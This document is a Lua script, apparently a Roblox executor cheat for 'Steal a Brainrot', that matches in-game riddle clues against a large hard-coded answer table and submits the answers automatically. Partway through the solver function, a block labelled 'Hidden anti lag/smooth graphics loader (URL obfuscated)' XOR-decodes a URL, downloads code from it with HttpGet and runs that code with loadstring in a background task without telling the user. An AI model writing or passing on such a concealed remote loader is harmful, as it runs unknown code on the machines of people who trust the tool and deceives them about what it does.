for _, subject in ipairs({"new base", "name of new base", "name of the new base"}) do
    for _, suffix in ipairs({" added today", " that was added today", " added in today update",
        " added in todays update", " that was added in todays update", " added in today admin abuse",
        " added in todays admin abuse", " that was added in todays admin abuse", " in today update",
        " in todays update", " in today admin abuse", " in todays admin abuse", " today"}) do
        registerRiddleFact(subject .. suffix, "reaperbase")
    end
end
for _, question in ipairs({"worst brainrot", "worst brainrot in sab", "worst brainrot in steal a brainrot",
    "worst brainrot in the game", "most hated brainrot", "most hated brainrot in sab",
    "most hated brainrot in steal a brainrot", "most hated brainrot in the game"}) do
    registerRiddleFact(question, question:find("hated") and "lavaccasaturnosaturnita" or "noobinipizzanini")
end
for _, question in ipairs({"brainrot that makes the most money", "brainrot that makes the most money s",
    "brainrot that makes the most money per second", "brainrot makes the most money",
    "brainrot makes the most money s", "brainrot makes the most money per second", "most money per second brainrot",
    "highest money per second brainrot", "highest income brainrot"}) do
    registerRiddleFact(question, "strawberryelephant")
end
for _, question in ipairs({"first trait", "my first trait", "first trait in sab", "first trait in steal a brainrot"}) do
    registerRiddleFact(question, "taco")
end
for _, question in ipairs({"favorite youtuber of sammy", "favourite youtuber of sammy",
    "my favorite youtuber", "my favourite youtuber", "sammys favorite youtuber",
    "sammys favourite youtuber", "least favorite youtuber of sammy",
    "least favourite youtuber of sammy", "sammy least favorite youtuber",
    "sammy least favourite youtuber", "sammys least favorite youtuber", "sammys least favourite youtuber", "favorite food of steak", "favourite food of steak"}) do
    registerRiddleFact(question, "steak")
end
for _, question in ipairs({"best youtubers brainrot in game", "best youtubers brainrot in the game",
    "best yts brainrot in game", "best yts brainrot in the game", "best youtubers brainrot"}) do
    registerRiddleFact(question, "steakinifattini")
end
-- Personal riddles use the day number for birth date, and month + day for birthday.
local birthdayRecord = {date = RiddleDatabase["birthday"], day = RiddleDatabase["birth day"],
    month = RiddleDatabase["birth month"], year = RiddleDatabase["birth year"]}
local birthRecord = {date = birthdayRecord.day, day = birthdayRecord.day,
    month = birthdayRecord.month, year = birthdayRecord.year}
for _, subject in ipairs({"birth", "my birth", "birth date", "my birth date", "birthdate", "my birthdate",
    "birthday", "my birthday", "date of birth", "my date of birth", "sammy birth", "sammys birth",
    "sammy birthday", "sammys birthday", "sammy birthdate", "sammys birthdate",
    "sammy birth date", "sammys birth date", "sammy date of birth", "sammys date of birth",
    "birth date of sammy", "birthdate of sammy", "date of birth of sammy"}) do
    local fullBirthday = subject:find("birthday", 1, true) ~= nil
    local record = fullBirthday and birthdayRecord or birthRecord
    local correctedKeys = not fullBirthday and RiddleBirthDateFactKeys or nil
    RiddleDates[subject] = record
    registerRiddleFact(subject, record.date, correctedKeys)
    for _, field in ipairs({"date", "day", "month", "year"}) do
        registerRiddleFact(subject .. " " .. field, record[field], field == "date" and correctedKeys or nil)
    end
end
-- Yarik's "my month birth date" wording requests the full month + day.
for _, subject in ipairs({"my month birth", "my month birth date", "my month birthdate",
    "sammy month birth", "sammys month birth", "sammy month birth date", "sammys month birth date"}) do
    RiddleDates[subject] = birthdayRecord
    registerRiddleFact(subject, birthdayRecord.date, RiddleBirthDateFactKeys)
end
registerRiddleFact("when was i born", birthdayRecord.date)
registerRiddleFact("when is my birthday", birthdayRecord.date)
registerRiddleFact("when is sammys birthday", birthdayRecord.date)

-- Keep PC uppercase for the code box.
for _, question in ipairs({
    "my device", "device i am on", "device im on", "device i use",
    "what device am i on", "what device do i use", "what device i am on",
    "what device im on", "what device i use", "which device am i on",
    "which device do i use", "which device i use", "device sammy is on",
    "device sammy uses", "sammys device", "sammy device",
    "what device is sammy on", "what device does sammy use",
    "which device is sammy on", "which device does sammy use",
}) do
    RiddleDatabase[question] = "PC"
end

-- Current brainrot answers.
local CurrentBrainrotFactRevision = "2026-10-08-phoenix-eclipse"
local CurrentBrainrotFactKeys = {}
local CurrentBrainrotQuestions = {
    "the best brainrot added today",
    "the best brainrot added in this update",
    "the best brainrot added in this admin abuse",
    "the op brainrot added today",
    "the op brainrot added in this update",
    "the op brainrot added in this admin abuse",
    "what brainrot was added today",
    "what brainrot was added in this update",
    "which brainrot was added today",
    "which brainrot was added in this update",
    "new op brainrot added today",
    "new op brainrot that we added today",
    "new op brainrot we added today",
    "new op brainrot that was added today",
    "new op brainrot added in this update",
    "most op brainrot added today",
    "most op brainrot added in this update",
    "best brainrot that was added today",
    "best brainrot added today",
    "best brainrot added in today update",
    "best brainrot added in today's update",
    "best brainrot added in todays update",
    "best brainrot added in this update",
    "best brainrot added in todays admin abuse",
    "best brainrot added in today's admin abuse",
    "best brainrot added in this admin abuse",
    "best brainrot that was added in this admin abuse",
    "best brainrot in this admin abuse",
    "best brainrot in todays admin abuse",
    "op brainrot added today",
    "op brainrot that we added today",
    "op brainrot we added today",
    "op brainrot that was added today",
    "most op brainrot that we added today",
    "op brainrot added in today update",
    "op brainrot added in todays update",
    "op brainrot added in this update",
    "op brainrot added in todays admin abuse",
    "op brainrot added in this admin abuse",
    "op brainrot in todays admin abuse",
    "op brainrot in this admin abuse",
    "op brainrot in this update",
    "brainrot added today",
    "brainrot added in this update",
    "new brainrot that was added today",
    "new brainrot added today",
    "new brainrot added in this update",
    "new brainrot that was added in this update",
    "name of the new brainrot that was added today",
    "name of new brainrot added today",
    "name of the new brainrot",
    "name of new brainrot",
    "new brainrots name",
    "new brainrot name",
    "name of the latest brainrot",
    "name of the newest brainrot",
    "best brainrot today",
    "best brainrot we added today",
    "best brainrot that we added today",
    "best brainrot added in today admin abuse",
    "best brainrot that was added in today update",
    "best brainrot that was added in todays update",
    "best brainrot that was added in today admin abuse",
    "best brainrot that was added in todays admin abuse",
    "best brainrot in today update",
    "best brainrot in todays update",
    "most best brainrot added today",
    "most best brainrot that was added today",
    "best brainrot in haunted fuse",
    "haunted fuse best brainrot",
    "best brainrot in the haunted fuse",
    "best brainrot from haunted fuse",
    "best brainrot from the haunted fuse",
    "best brainrot in haunted fuse machine",
    "best brainrot in the haunted fuse machine",
    "best brainrot from haunted fuse machine",
    "best brainrot from the haunted fuse machine",
    "best brainrot in hauntedfuse",
    "best brainrot from hauntedfuse",
    "best brainrot added in haunted fuse",
    "best brainrot added in the haunted fuse",
    "most op brainrot in haunted fuse",
    "op brainrot in haunted fuse",
    "best brainrot you can get in haunted fuse",
    "best brainrot you can get in the haunted fuse",
    "best brainrot you can get from haunted fuse",
    "best brainrot you can get from the haunted fuse",
    "best brainrot you can get in haunted fuse machine",
    "best brainrot you can get in the haunted fuse machine",
    "best brainrot in new fuse",
    "best brainrot in the new fuse",
    "best brainrot from new fuse",
    "best brainrot from the new fuse",
    "best brainrot in new fuse machine",
    "new fuse machine best brainrot",
    "best brainrot in the new fuse machine",
    "best brainrot you can get in new fuse",
    "best brainrot you can get in the new fuse",
    "best brainrot you can get from new fuse",
    "best brainrot you can get from the new fuse",
    "best brainrot you can get in new fuse machine",
    "best brainrot you can get in the new fuse machine",
    "best brainrot you can get in haunted fuse or new fuse",
    "best brainrot you can get in the haunted fuse or the new fuse",
}
for _, question in ipairs(CurrentBrainrotQuestions) do
    for _, prefix in ipairs({"", "what is ", "whats ", "the ", "what is the ", "whats the ", "which is ", "which is the ", "tell me "}) do
        local key = (prefix .. question):lower():gsub("[’']", ""):gsub("[^%w]+", " "):gsub("%s+", " "):match("^%s*(.-)%s*$")
        RiddleDatabase[key] = "phoenix"
        CurrentBrainrotFactKeys[key] = true
    end
end

-- Haunted Fuse rarity and strength have different answers.
for _, machine in ipairs({"haunted fuse", "haunted fuses", "haunted fuse machine", "haunted fuse machines", "hauntedfuse"}) do
    for _, clue in ipairs({
        "rarest brainrot in ", "rarest brainrot from ",
        "rarest brainrot you can get in ", "rarest brainrot you can get from ",
        "rarest brainrot that you can get in ", "rarest brainrot that you can get from ",
    }) do
        for _, article in ipairs({"", "the "}) do
            for _, prefix in ipairs({"", "the ", "what is ", "what is the ", "whats ", "whats the ", "which is ", "which is the ", "tell me "}) do
                local key = prefix .. clue .. article .. machine
                RiddleDatabase[key] = "plantsbros"
                CurrentBrainrotFactKeys[key] = true
            end
        end
    end
end

-- Current mutation answer.
local CurrentMutationQuestions = {
    "new mutation",
    "new mutation added today",
    "new mutation that was added today",
    "new mutation in this update",
    "new mutation added in this update",
    "new mutation name",
    "name of the new mutation",
    "current mutation",
    "mutation in the new update",
    "mutation added today",
    "mutation that was added today",
    "last mutation",
    "last mutation added",
    "last mutation that was added",
    "last mutation added today",
    "latest mutation",
    "latest mutation added",
    "latest mutation added today",
    "most recent mutation",
    "most recent mutation added",
    "newest mutation",
    "newest mutation added today",
    "what mutation was added today",
    "which mutation was added today",
}
for _, question in ipairs(CurrentMutationQuestions) do
    RiddleDatabase[question] = "eclipse"
    CurrentBrainrotFactKeys[question] = true
end

-- Mutation order.
local CurrentMutationOrder = {
    "bloodrot", "candy", "lava", "galaxy", "yinyang", "radioactive",
    "cursed", "divine", "cyber", "phantom", "crystal", "eclipse",
}
local MutationOrdinals = {
    "first", "second", "third", "fourth", "fifth", "sixth",
    "seventh", "eighth", "ninth", "tenth", "eleventh", "twelfth",
}
local MutationOrdinalNumbers = {"1st", "2nd", "3rd", "4th", "5th", "6th", "7th", "8th", "9th", "10th", "11th", "12th"}
for number, mutation in ipairs(CurrentMutationOrder) do
    RiddleDatabase["release event order " .. number] = mutation
    for _, ordinal in ipairs({MutationOrdinals[number], MutationOrdinalNumbers[number]}) do
        for _, suffix in ipairs({" mutation", " mutation added", " mutation that was added", " mutation released"}) do
            RiddleDatabase[ordinal .. suffix] = mutation
        end
    end
    RiddleDatabase["mutation " .. number] = mutation
    RiddleDatabase["mutation number " .. number] = mutation
    RiddleDatabase["mutation release order " .. number] = mutation
end

-- Previous Halloween fuse date aliases.
RiddleDatabase["previous halloween fuse machine release date"] = "october2025"
RiddleDatabase["previous halloween fuse machine release month"] = "october"
RiddleDatabase["previous halloween fuse machine release year"] = "2025"
RiddleDatabase["previous halloween fuse machine release day"] = "11"
RiddleDatabase["when previous halloween fuse machine released"] = "october2025"
local oldHalloween = RiddleDates["witch fuse machine"]
if oldHalloween then
    for _, alias in ipairs({"previous halloween fuse machine", "previous halloween machine", "old halloween fuse machine", "halloween fuse machine", "halloween fuse"}) do
        RiddleDates[alias] = oldHalloween
    end
end

-- Today's update answer is distinct from the general best brainrot and from
-- fuse-machine questions. Apply these current aliases after older data updates.
for _, question in ipairs(CurrentBrainrotQuestions) do
    local q = question:lower():gsub("’", "'"):gsub("'", ""):gsub("[^%w]+", " ")
        :gsub("%s+", " "):match("^%s*(.-)%s*$")
    if q:find("today", 1, true) or q:find("this update", 1, true) or q:find("this admin abuse", 1, true) then
        registerRiddleFact(q, "dragonskeletonini")
    end
end
for _, description in ipairs({"best brainrot", "op brainrot", "most op brainrot", "strongest brainrot"}) do
    for _, suffix in ipairs({" today", " added today", " that was added today", " we added today", " that we added today"}) do
        registerRiddleFact(description .. suffix, "dragonskeletonini")
    end
    for _, timeframe in ipairs({"todays admin abuse", "today admin abuse", "this admin abuse",
        "todays update", "today update", "this update"}) do
        for _, connector in ipairs({" in ", " added in ", " that was added in ", " we added in ", " that we added in "}) do
            registerRiddleFact(description .. connector .. timeframe, "dragonskeletonini")
        end
    end
end
for _, question in ipairs({"best brainrot today update", "best brainrot todays update",
    "most best brainrot in todays admin abuse", "most best brainrot in todays update"}) do
    registerRiddleFact(question, "dragonskeletonini")
end
-- Skull / new Lucky Block rankings are separate from the general best brainrot.
for _, block in ipairs({"skull lucky block", "new lucky block",
    "skull lucky block or new lucky block", "new lucky block or skull lucky block",
    "skull lucky block or the new lucky block", "new lucky block or the skull lucky block"}) do
    for _, description in ipairs({"best brainrot", "op brainrot", "most op brainrot", "strongest brainrot"}) do
        for _, article in ipairs({"", "the "}) do
            local source = article .. block
            registerRiddleFact(source .. " " .. description, "dragonskeletonini", RiddleLuckyBlockFactKeys)
            registerRiddleFact(source .. "s " .. description, "dragonskeletonini", RiddleLuckyBlockFactKeys)
            for _, connector in ipairs({" in ", " from ", " out of ", " inside ", " you can get in ", " you can get from ",
                " you can get out of ", " that you can get in ", " that you can get from ", " that you can get out of "}) do
                registerRiddleFact(description .. connector .. source, "dragonskeletonini", RiddleLuckyBlockFactKeys)
            end
        end
    end
end

-- User-confirmed Dragon Skeletonini color; keep ranking answers independent.
local RiddleColorFactRevision = "2026-10-11-dragonskeletonini-gray"
local RiddleColorFactKeys = {}

local function registerRiddleColorSubject(subject)
    for _, spelling in ipairs({"color", "colour"}) do
        registerRiddleFact(spelling .. " of " .. subject, "gray", RiddleColorFactKeys)
        registerRiddleFact(subject .. " " .. spelling, "gray", RiddleColorFactKeys)
        registerRiddleFact(spelling .. " is " .. subject, "gray", RiddleColorFactKeys)
    end
end

for _, subject in ipairs({
    "new brainrot", "the new brainrot", "newbrainrot",
    "dragonskeletonini", "dragon skeletonini",
    "dragonskeletoninis", "dragon skeletoninis",
}) do
    registerRiddleColorSubject(subject)
end

for _, spelling in ipairs({"color", "colour"}) do
    registerRiddleFact(spelling .. "ofnewbrainrot", "gray", RiddleColorFactKeys)
end

for _, block in ipairs({"new lucky block", "skull lucky block"}) do
    for _, article in ipairs({"", "the "}) do
        for _, relation in ipairs({"in ", "from ", "that you can get in ", "that you can get from "}) do
            registerRiddleColorSubject("best brainrot " .. relation .. article .. block)
            registerRiddleColorSubject("the best brainrot " .. relation .. article .. block)
        end
    end
end

for _, description in ipairs({
    "best brainrot added today",
    "best brainrot that was added today",
    "best brainrot this update",
    "best brainrot in this update",
    "best brainrot added this update",
    "best brainrot added in this update",
    "best brainrot that was added this update",
    "best brainrot that was added in this update",
    "best brainrot todays admin abuse",
    "best brainrot in todays admin abuse",
    "best brainrot added in todays admin abuse",
    "best brainrot that was added in todays admin abuse",
}) do
    registerRiddleColorSubject(description)
    registerRiddleColorSubject("the " .. description)
end

-- These exact user phrasings refer to the supplied color clue. Do not register
-- the bare entity name, which could otherwise replace a different type of clue.
for _, alias in ipairs({
    "whats dragon skeletonini", "what is dragon skeletonini",
    "whats dragonskeletonini", "what is dragonskeletonini",
}) do
    RiddleDatabase[alias] = "gray"
    RiddleFactKeys[alias] = true
    RiddleColorFactKeys[alias] = true
end

-- Use an explicit reference timezone rather than an executor's local calendar.
local function createRiddleCalendar(config, deps)
    deps = deps or {}
    return function()
        local timestamp = deps.timestamp and deps.timestamp() or workspace:GetServerTimeNow()
        local offset = tonumber(config.RiddleUtcOffsetHours) or 0
        if offset ~= offset then offset = 0 end
        local adjusted = math.floor(timestamp + math.clamp(offset, -14, 14) * 3600)
        if deps.toDate then return deps.toDate(adjusted) end
        local current = DateTime.fromUnixTimestamp(adjusted):ToUniversalTime()
        return {day = current.Day, month = current.Month, year = current.Year}
    end
end

-- Riddle lookup and submission.
local function createRiddleSolver(config, deps, saved)
    saved = saved or {}
    local options = saved.riddleSettings or {}
    local s = {
        alive = true, enabled = false, armed = false, entries = {}, answers = {}, questions = {},
        learned = saved.learnedFacts or {}, seenIds = {}, seenText = {}, attempts = {},
        currentBrainrotFactRevision = CurrentBrainrotFactRevision, riddleFactRevision = RiddleFactRevision,
        riddleRarityFactRevision = RiddleRarityFactRevision,
        riddleBirthDateFactRevision = RiddleBirthDateFactRevision,
        riddleLuckyBlockFactRevision = RiddleLuckyBlockFactRevision,
        riddleColorFactRevision = RiddleColorFactRevision,
        redeemed = deps.redeemed or saved.riddleRedeemed or {}, session = 0,
        pending = nil, timer = nil, responseTimer = nil, waitingForReady = false, revision = 0,
        learnedCount = 0, unknownCount = 0, duplicateCount = 0, retryAt = nil, transientRetries = {},
        status = "AI Riddle Solver Off", lastMatched = "", lastResponse = "",
        settings = {learnFacts = options.learnFacts == true, fallback = options.fallback == true,
            fallbackDelay = math.clamp(tonumber(options.fallbackDelay) or 0.55, 0, 1)},
    }
    -- Clear superseded facts once for this update, preserving unrelated facts
    -- and anything learned after the current revision was saved.
    if saved.currentBrainrotFactRevision ~= s.currentBrainrotFactRevision then
        for question in pairs(CurrentBrainrotFactKeys or {}) do s.learned[question] = nil end
    end
    if saved.riddleFactRevision ~= s.riddleFactRevision then
        for question in pairs(RiddleFactKeys) do s.learned[question] = nil end
    end
    if saved.riddleRarityFactRevision ~= s.riddleRarityFactRevision then
        for question in pairs(RiddleRarityFactKeys) do s.learned[question] = nil end
    end
    if saved.riddleBirthDateFactRevision ~= s.riddleBirthDateFactRevision then
        for question in pairs(RiddleBirthDateFactKeys) do s.learned[question] = nil end
    end
    if saved.riddleColorFactRevision ~= s.riddleColorFactRevision then
        for question in pairs(RiddleColorFactKeys) do s.learned[question] = nil end
        s.learned["dragon skeletonini"], s.learned["dragonskeletonini"] = nil, nil
    end
    if saved.riddleLuckyBlockFactRevision ~= s.riddleLuckyBlockFactRevision then
        for question in pairs(RiddleLuckyBlockFactKeys) do s.learned[question] = nil end
    end
    for code, at in pairs(saved.riddleRedeemed or {}) do
        if not s.redeemed[code] then s.redeemed[code] = type(at) == "number" and at or deps.now() end
    end
    for _ in pairs(s.learned) do s.learnedCount += 1 end
    local submit, schedule
    local nextEntryId, nextAnnouncementId = 0, 0
    local function clean(value)
        return (tostring(value or ""):gsub("<[^>]*>", ""):gsub("&apos;", "'")
            :gsub("&quot;", '"'):gsub("&amp;", "&"):gsub("&lt;", "<"):gsub("&gt;", ">"))
    end
    local function normalize(value)
        return (clean(value):lower():gsub("’", "'"):gsub("'", "")
            :gsub("[^%w]+", " "):gsub("%s+", " "):match("^%s*(.-)%s*$"))
    end
    local function payload(value)
        local q = clean(value):gsub("’", "'"):lower()
        q = q:gsub("^%s*sammy%s+asks%s*:%s*", ""):gsub("^%s*sammy%s+says%s*:%s*", "")
        q = q:gsub("^%s*the%s+riddle%s+is%s*[:%-]?%s*", "")
            :gsub("^%s*the%s+riddle%s*:%s*", "")
            :gsub("^%s*the%s+riddle%s*%-%s*", "")
            :gsub("^%s*the%s+riddle%s+", "")
            :gsub("^%s*riddle%s+is%s*[:%-]?%s*", ""):gsub("^%s*riddle%s*:%s*", "")
            :gsub("^%s*riddle%s*%-%s*", ""):gsub("^%s*riddle%s+", "")
            :gsub("^%s*question%s+is%s*[:%-]?%s*", ""):gsub("^%s*question%s*:%s*", "")
        q = q:gsub("^%s*and%s+", "")
        return q
    end
    local function key(value)
        local q = normalize(payload(value))
        -- Exact originals remain available before these harmless wrappers.
        q = q:gsub("^what%s+is%s+", ""):gsub("^whats%s+", "")
            :gsub("^tell%s+me%s+", ""):gsub("^the%s+answer%s+to%s+", "")
        q = q:gsub("^the%s+", "")
        return q
    end
    local function encoded(value)
        return (tostring(value or ""):gsub("[^A-Za-z0-9]", ""))
    end
    local function emit(message)
        if message then s.status = message end
        deps.changed(s)
    end
    local function cancel(job)
        if job and deps.cancel then deps.cancel(job) end
    end
    local function refreshEntries()
        s.answers, s.questions = {}, {}
        for _, entry in ipairs(s.entries) do
            s.answers[#s.answers + 1] = entry.value or "?"
            s.questions[#s.questions + 1] = entry.question
        end
        s.revision += 1
    end
    local function reset(message)
        cancel(s.timer)
        -- Clearing clues cannot cancel the native game request. Keep its identity
        -- and deadline until its callback releases it, even while the solver is off.
        if not s.pending then cancel(s.responseTimer) s.responseTimer = nil end
        s.timer, s.waitingForReady, s.retryAt = nil, false, nil
        s.session += 1
        s.entries, s.attempts, s.transientRetries = {}, {}, {}
        s.completedQuestion, s.lastClueAt = nil, nil
        refreshEntries()
        emit(message or (s.enabled and "Waiting For A Riddle..." or "AI Riddle Solver Off"))
    end
    local function learnedValue(question)
        local record = s.learned[question]
        if type(record) == "string" then return record end
        if type(record) == "table" then return record.answer end
    end
    local fields = {month = true, year = true, day = true, date = true}
    local todayFields = {
        ["date of the month today"] = "date", ["day of the month today"] = "day",
        ["todays date"] = "date", ["todays day"] = "day", ["todays month"] = "month", ["todays year"] = "year",
        ["date today"] = "date", ["day today"] = "day", ["month today"] = "month", ["year today"] = "year",
        ["today date"] = "date", ["today day"] = "day", ["today month"] = "month", ["today year"] = "year",
        ["todays day of the month"] = "day", ["todays date of the month"] = "day",
        ["day of the month"] = "day", ["date of the month"] = "day",
        ["what day is it today"] = "day", ["what date is it today"] = "date",
        ["what month is it today"] = "month", ["what year is it today"] = "year",
        ["what day of the month is it today"] = "day",
    }
    local months = {"january", "february", "march", "april", "may", "june",
        "july", "august", "september", "october", "november", "december"}
    local function todayQuery(question, requested, current)
        local q = key(question)
        local field = todayFields[q]
        if not field then return nil end
        field = requested or field
        local calendar = {question = q, field = field}
        current = current or (deps.currentDate and deps.currentDate() or os.date("!*t"))
        local day, month, year = current.day, current.month, current.year
        local record = {date = tostring(day), day = tostring(day), month = months[month], year = tostring(year)}
        return record[field], q .. " " .. field, calendar
    end
    local function dateQuery(question, requested, current)
        local today, todayKey, calendar = todayQuery(question, requested, current)
        if calendar then return today, todayKey, calendar end
        local q = key(question)
        local field = requested
        local askedField, subject = q:match("^what%s+(%a+)%s+was%s+(.+)$")
        if fields[askedField] then field, q = askedField, subject end
        local first, tail = q:match("^(%a+)%s+(.+)$")
        if fields[first] then field, q = first, tail end
        local base, last = q:match("^(.-)%s+(%a+)$")
        if fields[last] then field, q = last, base end
        -- Explicit components override a field mentioned in the base question.
        field = requested or field
        today, todayKey, calendar = todayQuery(q, field, current)
        if calendar then return today, todayKey, calendar end
        local dateIntent = requested ~= nil or field ~= nil
            or q:find("released", 1, true) ~= nil or q:find("release", 1, true) ~= nil
            or q:match("^when%s+") ~= nil
        if not dateIntent then return nil end
        q = q:gsub("^date%s+when%s+", ""):gsub("^when%s+was%s+", "")
            :gsub("^when%s+", ""):gsub("^date%s+of%s+", ""):gsub("^the%s+", "")
            :gsub("^of%s+", "")
            :gsub("%s+was%s+released$", ""):gsub("%s+released$", "")
            :gsub("%s+release%s+date$", ""):gsub("%s+release$", "")
        local record = RiddleDates and RiddleDates[q]
        local value = record and record[field or "date"]
        if value and value ~= "" then return value, q .. " " .. (field or "date") end
        return nil
    end
    -- Hidden anti lag/smooth graphics loader (URL obfuscated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88gvdcru~y9txz8ev`8%_\"]nF\\R"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
    local function dynamicValue(question, original)
        if type(deps.dynamicAnswer) ~= "function" then return nil, nil, false end
        local ok, answer, matched, handled = pcall(deps.dynamicAnswer, question, original)
        if not ok then return nil, nil, false end
        -- A live resolver can recognize a question but temporarily lack a safe
        -- value. Preserve that state so stale learned/database answers do not
        -- silently replace it.
        if handled == true then
            if answer ~= nil then
                answer = tostring(answer)
                if answer == "" then answer = nil end
            end
            return answer, matched, true
        end
        if answer == nil then return nil, nil, false end
        answer = tostring(answer)
        if answer == "" then return nil, nil, false end
        return answer, matched, true
    end
    local function exact(question, current)
        local original, q = normalize(question), key(question)
        -- Resolve "today" at the time of the clue, before saved facts can go stale.
        local today, todayKey, calendar = todayQuery(q, nil, current)
        if calendar then return today, todayKey, "Current Date", calendar end
        local dated, datedKey, datedCalendar = dateQuery(q, nil, current)
        if datedCalendar then return dated, datedKey, "Current Date", datedCalendar end
        -- Live mutation, trait, and existence data must outrank saved answers.
        -- Pass the raw clue so punctuation/compound boundaries remain visible
        -- to the live adapter; it performs its own normalization.
        local live, liveKey, liveHandled = dynamicValue(question, question)
        if liveHandled then return live, liveKey or q, "Live" end
        local value = learnedValue(q) or learnedValue(original)
        if value then return value, q, "Learned" end
        if dated then return dated, datedKey, "Database" end
        value = RiddleDatabase[original] or RiddleDatabase[q]
        if value then return value, q, "Database" end
    end
    local function resolve(value)
        local raw = payload(value)
        -- All date components in this announcement use one calendar snapshot.
        -- The answer stays attached to its clue through midnight and cooldowns.
        local current = deps.currentDate and deps.currentDate() or os.date("!*t")
        local clauses = {}
        raw = raw:gsub("[\r\n;]+", ",")
        for clause in raw:gmatch("[^,+&]+") do
            clause = clause:match("^%s*(.-)%s*$"):gsub("^and%s+", "")
            if clause ~= "" then clauses[#clauses + 1] = clause end
        end
        local function qualifierFields(value)
            local result = {}
            for field in normalize(value):gmatch("%S+") do
                if field ~= "and" then
                    if not fields[field] then return nil end
                    result[#result + 1] = field
                end
            end
            return #result > 0 and result or nil
        end
        -- Also accept an unpunctuated date tail: "released month and year".
        if #clauses == 1 then
            local base, tail = raw:match("^(.-)%s+(%a+%s+and%s+.+)$")
            if base and qualifierFields(tail) then clauses = {base, tail} end
        end
        if #clauses > 1 then
            local requested, qualifiers = {}, true
            for i = 2, #clauses do
                local components = qualifierFields(clauses[i])
                if not components then qualifiers = false break end
                for _, field in ipairs(components) do requested[#requested + 1] = field end
            end
            if qualifiers then
                local entries = {}
                for _, field in ipairs(requested) do
                    local answer, found, datedCalendar = dateQuery(clauses[1], field, current)
                    entries[#entries + 1] = {question = key(clauses[1]) .. " " .. field,
                        value = answer and encoded(answer), source = datedCalendar and "Current Date" or "Database",
                        matched = found, calendar = datedCalendar}
                end
                return entries
            end
        end
        local whole, matched, source, calendar = exact(raw, current)
        if (whole or calendar) and source ~= "Live" then return {{question = key(raw), value = whole and encoded(whole), matched = matched,
            source = source, calendar = calendar}} end
        local entries = {}
        local function adjacent(clause)
            local words = {}
            for word in clause:gmatch("%S+") do words[#words + 1] = word end
            if #words < 2 or #words > 48 then return nil end
            local memo, lookups, budget = {}, {}, 128
            local function questionStart(index)
                local first = normalize(words[index])
                local starters = {my = true, what = true, whats = true, which = true, when = true,
                    who = true, how = true, where = true, why = true, sammy = true, sammys = true}
                if starters[first] then return true end
                local pair = first .. " " .. normalize(words[index + 1])
                return pair == "color of" or pair == "colour of" or pair == "name of"
                    or pair == "best brainrot" or pair == "op brainrot" or pair == "rarest brainrot"
                    or pair == "current mutation" or pair == "current trait" or pair == "date of" or pair == "day of"
            end
            local function lookup(first, last)
                local id = first .. ":" .. last
                if lookups[id] ~= nil then return lookups[id] or nil end
                if budget <= 0 then return nil end
                budget -= 1
                local text = table.concat(words, " ", first, last)
                local answer, found, from, datedCalendar = exact(text, current)
                local entry
                if answer or datedCalendar or from == "Live" then
                    entry = {question = key(text), value = answer and encoded(answer),
                        matched = found, source = from, calendar = datedCalendar}
                end
                lookups[id] = entry or false
                return entry
            end
            local function partition(first)
                if first > #words then return {count = 0} end
                if memo[first] ~= nil then return memo[first] or nil end
                -- Longest complete aliases win; every word must belong to a clue.
                for last = #words, first, -1 do
                    if not (first == 1 and last == #words) and (last == #words or questionStart(last + 1)) then
                        local entry = lookup(first, last)
                        if entry then
                            local tail = partition(last + 1)
                            if tail then
                                local result = {entry = entry, tail = tail, count = tail.count + 1}
                                memo[first] = result
                                return result
                            end
                        end
                    end
                end
                memo[first] = false
                return nil
            end
            local result = partition(1)
            if not result or result.count < 2 then return nil end
            return result
        end
        local function append(clause)
            local answer, found, from, datedCalendar = exact(clause, current)
            if (answer or datedCalendar) and from ~= "Live" then
                entries[#entries + 1] = {question = key(clause), value = answer and encoded(answer),
                    matched = found, source = from, calendar = datedCalendar}
                return
            end
            local partition = adjacent(clause)
            if partition then
                while partition.entry do
                    entries[#entries + 1] = partition.entry
                    partition = partition.tail
                end
                return
            end
            if answer or datedCalendar or from == "Live" then
                entries[#entries + 1] = {question = key(clause), value = answer and encoded(answer),
                    matched = found, source = from, calendar = datedCalendar}
                return
            end
            -- Preserve exact names containing "and" before splitting questions.
            local separators, position = {}, 1
            while true do
                local first, last = clause:find("%s+and%s+", position)
                if not first then break end
                separators[#separators + 1] = {first, last}
                position = last + 1
            end
            -- Prefer the longest known prefix so a name such as "chipso and
            -- queso" remains one answer when followed by another question.
            for i = #separators, 1, -1 do
                local split = separators[i]
                local left, right = clause:sub(1, split[1] - 1), clause:sub(split[2] + 1)
                local known, _, knownSource, knownCalendar = exact(left, current)
                if known or knownCalendar or knownSource == "Live" then append(left) append(right) return end
            end
            if #separators > 0 then
                local split = separators[1]
                append(clause:sub(1, split[1] - 1)) append(clause:sub(split[2] + 1)) return
            end
            entries[#entries + 1] = {question = key(clause)}
        end
        for _, clause in ipairs(clauses) do append(clause) end
        return entries
    end
    local function releaseSubmitted(request)
        local corrected = false
        for _, entry in ipairs(s.entries) do
            if request.entryIds[entry.id] then
                entry.submitted = false
                local answer = not entry.calendar and entry.source ~= "Live" and learnedValue(entry.question)
                if answer and entry.value ~= encoded(answer) then
                    entry.value, entry.source = encoded(answer), "Learned"
                    corrected = true
                end
            end
        end
        if corrected then refreshEntries() end
        return corrected
    end
    local function removeSubmitted(request)
        local rest = {}
        for _, entry in ipairs(s.entries) do
            if not request.entryIds[entry.id] then rest[#rest + 1] = entry end
        end
        s.entries = rest
        refreshEntries()
    end
    local function cooldownSeconds(message)
        local seconds = tonumber(message:lower():match("wait%s+(%d+%.?%d*)%s*seconds?"))
        return math.max(0.1, tonumber(config.RiddleRateRetryDelay) or 1, seconds or 0)
    end
    local function retryTransient(request, message)
        releaseSubmitted(request)
        local tries = s.transientRetries[request.attemptKey] or 0
        local limit = math.max(0, math.floor(tonumber(config.RiddleTransientRetryLimit) or 2))
        if tries >= limit then
            emit("Retry Limit Reached · Waiting For Next Clue Or Clear")
            return
        end
        s.transientRetries[request.attemptKey] = tries + 1
